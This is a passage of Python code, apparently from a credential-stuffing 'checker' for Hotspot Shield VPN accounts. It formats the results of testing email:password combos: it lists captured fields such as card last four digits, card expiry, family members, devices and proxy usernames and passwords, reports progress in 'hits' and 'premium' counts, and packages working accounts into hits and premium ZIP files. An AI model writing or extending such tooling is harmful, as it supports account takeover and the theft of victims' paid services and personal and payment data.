    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"expiry", "next_payment_date", "days_left",
            "auto_renew", "cancelled", "cancel_type",
            "on_hold", "trial", "billing_period",
            "start_date", "subscriptions_count",
            "subscriptions_active", "subscriptions_detail",
            "price", "currency", "renewal_price",
            "discount", "payment_method", "is_credit_card",
            "card_brand", "card_last4", "card_expiry",
            "billing_country", "payments_count",
            "payments_total", "first_payment",
            "first_payment_date", "last_payment",
            "last_payment_date", "payments_detail",
            "payment_names", "family_plan", "family_role",
            "family_members_count", "family_max_members",
            "family_seats_used", "family_free_slots",
            "family_owner", "family_expiry",
            "family_members_detail", "partner_id",
            "vendor_id"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "subscription_status",
      "is_premium", "plan_active", "expiry",
      "next_payment_date", "days_left", "auto_renew",
      "cancelled", "cancel_type", "on_hold", "expired",
      "trial", "billing_period", "start_date",
      "subscriptions_count", "subscriptions_active",
      "subscriptions_detail", "price", "currency",
      "renewal_price", "discount")),
    ("Payment", "card", "💳",
     ("payment_method", "is_credit_card", "card_brand",
      "card_last4", "card_expiry", "billing_country",
      "payments_count", "payments_total", "first_payment",
      "first_payment_date", "last_payment",
      "last_payment_date", "payments_detail",
      "payment_names")),
    ("Family", "users", "👨‍👩‍👧",
     ("family_plan", "family_role",
      "family_members_count", "family_max_members",
      "family_seats_used", "family_free_slots",
      "family_owner", "family_expiry",
      "family_members_detail")),
    ("Devices", "shield", "🛡️",
     ("devices_count", "device_limit", "devices",
      "device_platforms", "device_last_sign",
      "device_first_sign", "apps", "apps_count",
      "apps_disabled", "apps_detail",
      "proxy_username", "proxy_password", "proxy_hosts",
      "proxy_working", "proxy_host", "proxy_port")),
    ("Account", "user", "👤",
     ("username", "email_masked", "email_verified",
      "name", "language", "timezone", "notifications",
      "notifications_count", "notifications_detail",
      "router_locations", "router_locations_count",
      "newsletter", "country", "member_since",
      "last_login", "updated_at", "referral_code",
      "credits", "partner_id", "vendor_id",
      "extra_fields", "account_id")),
    ("Check", "key", "🔑",
     ("twofa", "twofa_method", "password_changed",
      "problem", "login_route", "live_check",
      "checked_at")),
]


def _cap_view(cap):
    cap = dict(cap or {})
    extra = cap.get("extra_fields")
    if isinstance(extra, dict):
        cap["extra_fields"] = "; ".join(
            "%s: %s" % (k, v) for k, v in extra.items()) \
            or None
    return cap


def plain_capture(cap, mailpass=None):
    line = sc.plain_capture(_cap_view(cap), CAPTURE_ROWS,
                            _FREE_NA, mailpass)
    hosts = (cap or {}).get("proxy_list") or []
    if isinstance(hosts, str):
        hosts = [h.strip() for h in hosts.split(",") if h.strip()]
    if hosts:
        mail = (mailpass or "").split(":")[0] or \
            (cap or {}).get("email_masked") or "account"
        block = ["ProxyCount [%d]" % len(hosts)]
        for h in hosts:
            block.append("  proxy [%s] %s" % (mail, h))
        line = line + "\n" + "\n".join(block)
    return line


def format_hotspotshield_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, _cap_view(cap),
                          CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_hotspotshield_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail,
                             CMD)


def format_hotspotshield_progress(done, total, hits=0,
                                  premium=0, free=0, failed=0,
                                  stage="checking", skipped=0,
                                  elapsed_s=None,
                                  last_hits=None, bad=None,
                                  errors=None, on_hold=0,
                                  expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage,
                              skipped, elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)


def format_hotspotshield_summary(results, total, meta=None,
                                 stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results,
                             total, meta, stopped)


def _results_view(results):
    out = []
    for r in results or []:
        r = dict(r)
        r["capture"] = _cap_view(r.get("capture"))
        out.append(r)
    return out


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             _results_view(results),
                             source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        _results_view(results), source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, _results_view(results),
                                source_name)
